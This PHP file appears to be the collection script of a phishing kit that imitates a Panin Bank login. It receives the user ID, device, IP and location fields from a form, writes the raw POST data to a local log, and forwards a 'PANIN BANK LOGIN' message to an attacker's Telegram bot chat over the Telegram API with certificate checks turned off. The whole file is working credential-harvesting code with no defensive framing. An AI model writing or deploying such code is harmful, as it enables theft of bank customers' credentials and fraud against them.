<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
include "./send.php";
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // Log received data untuk debugging
    $log_data = "[" . date('Y-m-d H:i:s') . "] Received POST data: " . print_r($_POST, true) . "\n";
    file_put_contents('telegram_debug.log', $log_data, FILE_APPEND);
    
    $data = [
        'user_id' => $_POST['user_id'] ?? 'N/A',
        'device_type' => $_POST['device_type'] ?? 'N/A',
        'ip' => $_POST['ip'] ?? 'N/A',
        'city' => $_POST['city'] ?? 'N/A',
        'country' => $_POST['country'] ?? 'N/A',
        'timestamp' => $_POST['timestamp'] ?? 'N/A',
    
    ];

    $message = "
PANIN BANK LOGIN 

User ID: {$data['user_id']} 

Device: {$data['device_type']}
City: {$data['city']}
    ";

    $url = "https://api.telegram.org/bot{$id_bot}/sendMessage";
    $postData = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    
    // Log curl response
    $curl_log = "[" . date('Y-m-d H:i:s') . "] CURL Response: " . $response . "\nHTTP Code: " . $httpCode . "\n";
    if (curl_error($ch)) {
        $curl_log .= "CURL Error: " . curl_error($ch) . "\n";
    }
    file_put_contents('telegram_debug.log', $curl_log, FILE_APPEND);
    
    curl_close($ch);
    
    if ($httpCode == 200) {
        echo 'Message sent to Telegram';
    } else {
        echo 'Failed to send message to Telegram. HTTP Code: ' . $httpCode;
    }
} else {
    http_response_code(405);
    echo 'Method not allowed';
}
?>